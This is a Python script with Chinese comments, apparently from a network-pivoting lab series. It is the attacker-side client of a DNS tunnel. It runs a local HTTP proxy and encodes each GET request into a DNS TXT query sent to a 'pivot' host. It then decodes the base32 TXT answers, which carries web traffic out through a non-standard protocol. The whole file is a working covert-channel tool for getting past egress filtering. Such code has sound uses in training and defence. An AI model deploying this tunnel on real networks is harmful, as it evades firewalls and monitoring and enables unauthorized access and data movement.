#!/usr/bin/env python3
"""L7 DNS 隧道 —— 攻击机侧客户端（Python 标准库实现）。

本地起 HTTP 代理，把请求编码成 DNS TXT 查询发给边界机，
再从 TXT 响应里解出正文。curl -x 直接用。

这跟 L5 的 ICMP 客户端是同一个套路：本地标准接口 + 非常规协议出网。
区别只在"翻译成什么"——L5 翻译成 ICMP payload，L7 翻译成 DNS 查询。
"""

import base64
import socket
import struct
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit

DNS_SERVER = "pivot"
DNS_PORT = 5300
LOCAL_PORT = 18081


def build_query(name):
    """构造 DNS TXT 查询包。"""
    labels = name.split(".")
    qname = b"".join(bytes([len(x)]) + x.encode() for x in labels) + b"\x00"
    header = struct.pack("!HHHHHH", 0xBEEF, 0x0100, 1, 0, 0, 0)
    return header + qname + struct.pack("!HH", 16, 1)


def skip_name(data, offset):
    """跳过一个 DNS name，返回跳过后的偏移（支持指针压缩）。"""
    while True:
        length = data[offset]
        if length == 0:
            return offset + 1
        if length & 0xC0 == 0xC0:
            return offset + 2
        offset += 1 + length


def parse_txt(data):
    """从 DNS 响应中提取 TXT rdata，拼接后 base32 解码。

    做法：先跳过 question 区（用 qdcount 循环 skip_name + 4 字节 type/class），
    再读 answer 的 name/type/class/ttl/rdlength，最后取 rdata。
    """
    if len(data) < 12:
        raise RuntimeError("short DNS response")
    qdcount = struct.unpack("!H", data[4:6])[0]
    ancount = struct.unpack("!H", data[6:8])[0]
    if ancount == 0:
        raise RuntimeError("no answer")

    offset = 12
    for _ in range(qdcount):
        offset = skip_name(data, offset)
        offset += 4  # qtype + qclass

    offset = skip_name(data, offset)  # answer name（通常是 \xc0\x0c 指针）
    rtype, _rclass = struct.unpack("!HH", data[offset:offset + 4])
    offset += 4
    _ttl, rdlength = struct.unpack("!IH", data[offset:offset + 6])
    offset += 6
    rdata = data[offset:offset + rdlength]

    parts = []
    i = 0
    while i < len(rdata):
        n = rdata[i]
        parts.append(rdata[i + 1:i + 1 + n])
        i += 1 + n
    encoded = b"".join(parts)
    return base64.b32decode(encoded + b"=" * (-len(encoded) % 8))


def dns_get(host, port, path):
    """把 GET 请求编码进 DNS 查询，返回正文。"""
    marker = path.strip("/").replace("/", "-") or "root"
    qname = f"get.{host}.{port}.{marker}.t.lab"
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(10)
    sock.sendto(build_query(qname), (DNS_SERVER, DNS_PORT))
    data, _ = sock.recvfrom(65535)
    sock.close()
    result = parse_txt(data)
    if result.startswith(b"ERR "):
        raise RuntimeError(result.decode())
    return result


class Proxy(BaseHTTPRequestHandler):
    """本地 HTTP 代理：绝对 URI 的 GET 转成 DNS 查询。"""

    protocol_version = "HTTP/1.1"

    def do_GET(self):
        u = urlsplit(self.path)
        if not u.hostname:
            self.send_error(400, "absolute URI required")
            return
        try:
            body = dns_get(u.hostname, u.port or 80, u.path or "/")
        except Exception as exc:
            self.send_error(502, str(exc))
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def main():
    print(f"[dns-client] local proxy on :{LOCAL_PORT}, tunnel via DNS -> {DNS_SERVER}:{DNS_PORT}", flush=True)
    ThreadingHTTPServer(("0.0.0.0", LOCAL_PORT), Proxy).serve_forever()


if __name__ == "__main__":
    main()
